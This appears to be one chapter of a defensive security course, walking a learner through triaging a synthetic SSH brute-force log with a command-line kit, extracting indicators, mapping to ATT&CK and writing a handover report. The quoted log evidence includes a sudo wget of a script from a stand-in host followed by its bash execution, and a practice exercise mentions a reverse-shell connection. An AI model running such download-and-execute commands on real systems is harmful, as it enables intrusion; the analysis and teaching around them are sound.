<!-- Status: Completed 2026-03-14 | Active: part-05 | Next: part-06 -->

# Part 5 — The Full Investigation: Working brutus-auth.log Like a Shift Analyst

**Prerequisites:** Parts 0–4 completed (pipeline and CLI working) · **Rigor path:** Applied → Analytical → Deep-Dive · **Estimated study time:** ~60 minutes

Everything so far was mechanics. Now you do the job. One file — `app/samples/brutus-auth.log` — holds a complete intrusion story in 47 lines: an SSH password-guessing burst, a successful login, a script download, and an execution. You will run the CLI exactly as a shift analyst would: triage, indicator extraction, ATT&CK lookup — then read the log with your own eyes, connect the events into an incident narrative, and produce the handover report.

> [!JARGON] **Handover report** — the document a finishing analyst leaves for the next shift or the case handler: what happened, the evidence ids, the indicators, and the recommended next actions. It must be understandable without access to your terminal scrollback.

## What Are We Investigating?

The sample is synthetic training data (labeled *sample data*, all timestamps pinned to 2026-03-14, drawn in the style of classic SSH brute-force lab scenarios). The storyline it encodes: from 09:00:07 to 09:03:52 UTC, host `sentinel-web-01` absorbs 26 failed SSH password attempts from `65.2.161.68`, cycling through ten usernames. Ninety seconds later that same IP logs in successfully as the valid user `deploy`. Two sudo commands follow: a `wget` pulling `http://cdn-updates.example/s.sh` into `/tmp`, then a `bash` execution of the downloaded script.

## Why Walk It With the CLI?

Because the CLI is the habit-forming interface. In a real SOC you will have a SIEM; the workflow underneath is identical — run detections, extract indicators, name the technique, interpret by hand, write it up. Practicing the skeleton on a 47-line file where you can verify every number by counting lines is how the habit becomes trustworthy at 47 million lines.

## When Do You Escalate From Tool to Judgment?

The moment the tool goes quiet. This investigation has two such moments, and both are deliberate teaching points: the ruleset does *not* fire on the successful login (the rule expects `invalid user` — `deploy` is a real account), and it does *not* fire on the two sudo commands (`AUTH-SUDO-SPIKE-001` needs 5 in 900 seconds). The tool found the door being knocked on; you must notice the door opening.

## How Is the Walkthrough Structured?

Five steps: open the case with `triage`, hunt indicators with `ioc`, name the behavior with `attack`, interpret the timeline by hand, and write the handover. Every command runs from the `app/` directory with the kit built (`npm run build:lib` — done in Part 2).

## Step 1 — Open the Case: Triage

### The Target

Produce the triage report and save it as the handover skeleton.

### The Concept

`triage` is the front door: parse, detect, extract, narrate, render. Adding `--report` writes the markdown to disk; `--json` prints the full report object on stdout. Running both in one command gives you the machine-readable copy and the human-readable file in one shot.

### The Implementation

```bash
mkdir -p reports
node dist/cli.js triage --input samples/brutus-auth.log --json --report reports/brutus-handover.md
```

### The Verification

On stdout you get the complete report — the same JSON you inspected field by field in Part 4 (47 events, `bySource` `{"auth": 47}`, window `09:00:07Z → 09:05:47Z`, one finding: `SSH-BRUTE-001`, severity `critical`, `count` 26, four IOCs, the narrative ending in "block at the edge and reset affected credentials"). On stderr the CLI confirms the artifact:

```log
report written to reports/brutus-handover.md
```

Exit code 0. The case is open and the skeleton exists on disk.

## Step 2 — Hunt the Indicators

### The Target

Extract every IOC in the file with the `ioc` subcommand and classify each one.

### The Concept

`ioc` runs `extractIocs` over the *whole file text* in one pass — note the ordering consequence from Part 4: URLs are collected first, then IPs, then hashes, then domains, so this output differs in order from the per-event IOC map inside the triage report. Same four indicators, different presentation.

### The Implementation

```bash
node dist/cli.js ioc --input samples/brutus-auth.log
```

### The Verification

```json
[
  {
    "kind": "url",
    "value": "http://cdn-updates.example/s.sh"
  },
  {
    "kind": "ip",
    "value": "65.2.161.68"
  },
  {
    "kind": "domain",
    "value": "cdn-updates.example"
  },
  {
    "kind": "domain",
    "value": "s.sh"
  }
]
```

Four indicators, three distinct judgments:

1. **`65.2.161.68`** — the attacker source. Public (no private-range context), present in every failed and successful login line. This is your blocking candidate.
2. **`http://cdn-updates.example/s.sh`** — the staging URL from the sudo command. "cdn-updates" is innocuous branding; the request pattern (downloaded to `/tmp` via sudo wget) is what makes it hostile.
3. **`cdn-updates.example`** — the staging domain, worth blocking and worth a retro-hunt across other hosts' logs.
4. **`s.sh`** — an extraction artifact: the URL path's filename matched the domain regex. A lesson in indicator hygiene, not a domain: flag it in your notes, do not block it.

## Step 3 — Name the Behavior

### The Target

Resolve the attack technique with the `attack` subcommand and anchor the case in ATT&CK vocabulary.

### The Concept

Detectors see patterns; cases need names. `attack` looks up a technique id in the kit's built-in map and returns the canonical name, tactic, and URL. Using the same id everywhere — finding, ticket, report — is what lets a manager roll up "how many T1110.001 attempts did we see this quarter?".

> [!JARGON] **T1110.001 (Password Guessing)** — the ATT&CK sub-technique for guessing passwords for known or guessed account names, of which SSH brute force is the textbook case. Its parent, T1110 Brute Force, sits under the Credential Access tactic.

### The Implementation

```bash
node dist/cli.js attack --tech T1110.001
```

### The Verification

```json
{
  "id": "T1110.001",
  "name": "Password Guessing",
  "tactic": "Credential Access",
  "url": "https://attack.mitre.org/techniques/T1110/001/"
}
```

Open that URL in a browser and skim the sub-technique page — cross-referencing the live ATT&CK documentation is part of the analyst habit, not an optional extra.

## Step 4 — Read the Story by Hand

### The Target

Connect the 26 failures, the successful login, and the sudo commands into one timeline — including the two events the rules did *not* flag.

### The Concept

Tools enumerate; analysts narrate. The vocabulary from Part 1 tags each line, so the 47 events decompose cleanly: 26 `failed_password`, 9 `invalid_user` companions, 1 `accepted_password`, 1 `session_opened`, 2 `sudo_command`, and 8 `other` (the `systemd-logind` "New session" lines the vocabulary does not interpret). Now you put the numbers into an order of events.

### The Implementation

No new code — this step is reading `samples/brutus-auth.log` with the parser's eyes. Use `grep -n` to walk the key beats:

```bash
grep -n "Accepted password" samples/brutus-auth.log
grep -n "sudo" samples/brutus-auth.log
```

### The Verification

```log
44:Mar 14 09:05:15 sentinel-web-01 sshd[2340]: Accepted password for deploy from 65.2.161.68 port 44298 ssh2
46:Mar 14 09:05:45 sentinel-web-01 sudo: deploy : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/wget http://cdn-updates.example/s.sh -O /tmp/s.sh
47:Mar 14 09:05:47 sentinel-web-01 sudo: deploy : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash /tmp/s.sh
```

The narrative, beat by beat:

1. **09:00:07–09:03:52 — the guessing burst (26 failures, `auth-001` to `auth-035`).** Cadence 7–11 seconds per attempt, all from `65.2.161.68`, ascending source ports `44210`–`44235`. The username list cycles: `admin` 3 tries, `test` 3, `oracle` 5 (the most-targeted name), `postgres` 3, `ubuntu` 3, `deploy` 3, `guest` 2, `admin1` 2, `root123` 2. Nine of the failures carry a companion `Invalid user` line — sshd confirming those accounts do not exist. The last username tried before the break-in: `deploy`.
2. **09:04:01–09:05:04 — the pause.** Eight `systemd-logind` "New session" lines for `deploy`, all classified `other`. Something is now acting as `deploy` before any SSH success line — in a real investigation this gap is worth a question to the system owner.
3. **09:05:15 — the compromise event (`auth-044`).** `Accepted password for deploy from 65.2.161.68 port 44298`. Same IP as the burst; a new source port. `SSH-INVALID-SUCCESS-001` stays silent by design — the rule catches successful logins for *nonexistent* users, and `deploy` is a real account whose password the attacker eventually guessed. The rule's silence is not safety; it is a scope boundary you must close by hand.
4. **09:05:16 — session opens (`auth-045`).** The PAM line confirms an interactive session. Note the parser captures `user` here as `deploy(uid=1001)` — the raw edge you met in Part 1.
5. **09:05:45–09:05:47 — the second stage (`auth-046`, `auth-047`).** Sudo as root: download the script, run the script. In ATT&CK terms: T1105 (Ingress Tool Transfer) followed by T1059 (Command and Scripting Interpreter). Your custom rules from Part 3 (`rules/lab-staging.json`) catch exactly this pair — run `node dist/cli.js triage --input samples/brutus-auth.log --rules rules/lab-staging.json --json` and compare its findings against this timeline.

> [!PITFALL] **Pitfall Trap — The Quiet Success.** The scariest line in this file is the *only* one the built-in rules do not flag: the accepted password. Brute-force alerts get tuned, blocked, and archived; the successful login after them is the incident. Always pair a brute-force finding with the question "did anything from this IP *succeed*?"

> [!KEY] **Key Concept — Alert Versus Incident.** The finding says "someone hammered the door" (T1110.001, critical). The incident is "someone got in and staged a tool" (T1078 Valid Accounts → T1105 → T1059). The CLI produced the alert in Step 1; Steps 2–4 are what turn it into an incident narrative.

## Step 5 — Write the Handover

### The Target

Produce the finished markdown handover and check it against the renderer's contract.

### The Concept

The file from Step 1 is already the handover — that is the pipeline's point. Your Step 4 narrative does not replace the generated report; it completes it. The generated document carries the machine-verifiable facts (scope, finding, indicators, recommendations, explicit "analyst decision pending"), and you append the human timeline as case notes.

### The Implementation

```bash
cat reports/brutus-handover.md
```

Then append your case-note timeline (edit the Case Notes section to add the beats from Step 4), or simply diff the file against a fresh run to prove reproducibility:

```bash
node dist/cli.js triage --input samples/brutus-auth.log --report reports/brutus-recheck.md >/dev/null 2>&1
diff <(grep -v "_Generated" reports/brutus-handover.md) <(grep -v "_Generated" reports/brutus-recheck.md) && echo "reproducible: identical apart from the generation timestamp"
```

### The Verification

`reports/brutus-handover.md`, exactly as the renderer wrote it (only the timestamp is yours):

````markdown
# Triage Report — samples/brutus-auth.log

_Generated 2026-03-14T10:22:41.318Z by sentinel-triage-kit. Sample/laboratory data must be verified before any blocking action._

## Executive Summary

Triage of **samples/brutus-auth.log** (47 events) produced 1 finding, worst severity **critical**. Top items: **SSH credential brute force** (26×, critical, T1110.001). Immediate attention: Confirm the source IP is external, review successful logins from the same IP, then block at the edge and reset affected credentials.

## Scope

| Metric | Value |
| --- | --- |
| Events | 47 |
| Events (auth) | 47 |
| Window (UTC) | 2026-03-14T09:00:07.000Z → 2026-03-14T09:05:47.000Z |

## Findings

| Severity | Finding | Count | ATT&CK | Rule |
| --- | --- | --- | --- | --- |
| critical | SSH credential brute force | 26 | [T1110.001](https://attack.mitre.org/techniques/T1110/001/) | SSH-BRUTE-001 |

### SSH credential brute force (SSH-BRUTE-001, critical)

Repeated failed SSH password attempts for the same source address within a sliding window.

```log
Mar 14 09:00:07 sentinel-web-01 sshd[2000]: Failed password for invalid user admin from 65.2.161.68 port 44210 ssh2
```

**Recommended next step:** Confirm the source IP is external, review successful logins from the same IP, then block at the edge and reset affected credentials.

## Indicators

| Kind | Value | Context |
| --- | --- | --- |
| ip | 65.2.161.68 |  |
| url | http://cdn-updates.example/s.sh |  |
| domain | cdn-updates.example |  |
| domain | s.sh |  |

## Case Notes

- Evidence preserved: the events and the generated report file.
- Verdict: _analyst decision pending — this report does not make the final call._
- Next review: after containment/eradication actions complete.
````

Your handover, ready to attach to a case: the executive summary a manager can forward, the finding a reviewer can re-verify by event id, the indicators a network team can action, and an explicit line that *the analyst, not the tool, owns the verdict*.

> [!TOOLBOX] **MITRE ATT&CK website** — the free, public knowledge base at attack.mitre.org (data under CC BY 4.0 terms; ATT&CK is a registered trademark of The MITRE Corporation). Every `mitreUrl` in this kit's findings and reports points there.

> [!CARTOON] **Cartoon — The Second Knock.** A guard files a report: "Same stranger knocked 26 times!" while, in the background, the stranger is already inside making tea. Lesson: count the knocks, then always check whether a knock succeeded.

:::deep-dive
Why did the densest window capture all 26 failures? The rule slides a 600-second window anchored at each match; first failure 09:00:07, last 09:03:52 — a 225-second span. Even a stricter 240-second rule would have caught the burst intact, while a 300-second *fixed* clock bucket could have split the burst across minute boundaries. This is why match-anchored sliding windows (Part 3's deep-dive) are the standard shape for burst detection.
:::

:::simulation
Case variants, for practice on your own. (1) Run the same commands against `samples/webshell-portscan.jsonl` with `--format network` — 31 events, one `high` finding (`NET-CONN-BURST-001`, count 30, T1046), and the reverse-shell row `WQf reverse1` (dport 4444, bytes_in 14910) as your hand-read "quiet success" analog. (2) Run `samples/telly-exfil.jsonl` — 30 events, `NET-EXFIL-BIG-OUT-001` at count 30, beacon cadence exactly 60 seconds. Write a three-beat handover narrative for each, in the Step 4 style.
:::

## What You Built and What Is Next

You have now done the complete analyst loop on real (synthetic) data: triage the noise into one critical finding, extract and classify indicators, name the technique in shared vocabulary, read past the rules' scope boundaries to find the compromise and the second stage, and ship a handover that a stranger could act on. Next up: Part 6, where `src/advisor.ts` adds a drafted-opinion layer — a deterministic heuristic advisor, a remote advisor with schema validation and timeouts, and a fallback chain that never lets AI availability block triage.
